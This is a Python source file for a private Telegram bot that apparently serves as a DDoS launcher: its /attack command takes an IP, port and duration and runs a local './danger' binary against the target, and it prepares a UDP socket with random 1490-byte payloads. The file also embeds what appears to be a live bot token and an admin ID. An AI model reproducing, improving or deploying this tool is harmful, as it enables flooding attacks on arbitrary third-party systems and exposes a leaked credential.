print ("\033[91m")
import sys
import os
import time
import socket
import random
#Code Time
from datetime import datetime
now = datetime.now()
hour = now.hour
minute = now.minute
day = now.day
month = now.month
year = now.year
import asyncio
import os
import time
from telegram import Update
from telegram.ext import Application, CommandHandler, ContextTypes

sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
bytes = random._urandom(1490)

# 🔐 TOKEN (hidden rakho)
TELEGRAM_BOT_TOKEN = os.getenv("8364126545:AAFWbOo4ZrWDibptnyc4Dls9yXHR5bLAZSc")

# 👑 ADMIN ID
ADMIN_USER_ID = 5081973615

# 🔒 PRIVATE USERS (file hata diya)
ALLOWED_USERS = {123456789}

attack_in_progress = False

# ⏱️ cooldown
last_used = {}
COOLDOWN = 60


# 🚀 START
async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    chat_id = update.effective_chat.id

    # ❌ group block
    if update.effective_chat.type != "private":
        await context.bot.send_message(chat_id=chat_id, text="❌ Private chat only")
        return

    # ❌ access check
    if update.effective_user.id not in ALLOWED_USERS:
        await context.bot.send_message(chat_id=chat_id, text="❌ Access Denied")
        return

    message = "🔥 Private Bot Active\nUse /attack"
    await context.bot.send_message(chat_id=chat_id, text=message)


# 👑 MANAGE USERS
async def manage(update: Update, context: ContextTypes.DEFAULT_TYPE):
    chat_id = update.effective_chat.id

    if update.effective_user.id != ADMIN_USER_ID:
        await context.bot.send_message(chat_id=chat_id, text="❌ Admin only")
        return

    if len(context.args) != 2:
        await context.bot.send_message(chat_id=chat_id, text="Usage: /manage add|rem user_id")
        return

    cmd, uid = context.args
    uid = int(uid)

    if cmd == "add":
        ALLOWED_USERS.add(uid)
        await context.bot.send_message(chat_id=chat_id, text=f"✅ {uid} added")

    elif cmd == "rem":
        ALLOWED_USERS.discard(uid)
        await context.bot.send_message(chat_id=chat_id, text=f"✅ {uid} removed")


# ⚔️ RUN
async def run_attack(chat_id, ip, port, duration, context):
    global attack_in_progress
    attack_in_progress = True

    try:
        process = await asyncio.create_subprocess_shell(
            f"./danger {ip} {port} {duration} 10",
            stdout=asyncio.subprocess.PIPE,
            stderr=asyncio.subprocess.PIPE
        )

        await process.communicate()

    except Exception as e:
        await context.bot.send_message(chat_id=chat_id, text=f"❌ Error: {e}")

    finally:
        attack_in_progress = False
        await context.bot.send_message(chat_id=chat_id, text="✅ Done")


# ⚔️ ATTACK
async def attack(update: Update, context: ContextTypes.DEFAULT_TYPE):
    global attack_in_progress

    chat_id = update.effective_chat.id
    user_id = update.effective_user.id

    # ❌ private only
    if update.effective_chat.type != "private":
        await context.bot.send_message(chat_id=chat_id, text="❌ Private only")
        return

    # ❌ allowed check
    if user_id not in ALLOWED_USERS:
        await context.bot.send_message(chat_id=chat_id, text="❌ Access Denied")
        return

    # ⏱️ cooldown
    if user_id in last_used:
        if time.time() - last_used[user_id] < COOLDOWN:
            await context.bot.send_message(chat_id=chat_id, text="⏳ Wait before next use")
            return

    last_used[user_id] = time.time()

    if attack_in_progress:
        await context.bot.send_message(chat_id=chat_id, text="⚠️ Already running")
        return

    if len(context.args) != 3:
        await context.bot.send_message(chat_id=chat_id, text="Usage: /attack ip port time")
        return

    ip, port, duration = context.args

    await context.bot.send_message(chat_id=chat_id, text=f"⚔️ Started {ip}:{port}")

    asyncio.create_task(run_attack(chat_id, ip, port, duration, context))


# 🚀 MAIN
def main():
    if not TELEGRAM_BOT_TOKEN:
        print("❌ BOT_TOKEN not set")
        return

    app = Application.builder().token(TELEGRAM_BOT_TOKEN).build()

    app.add_handler(CommandHandler("start", start))
    app.add_handler(CommandHandler("manage", manage))
    app.add_handler(CommandHandler("attack", attack))

    print("✅ Bot running...")
    app.run_polling()


if __name__ == "__main__":
    main()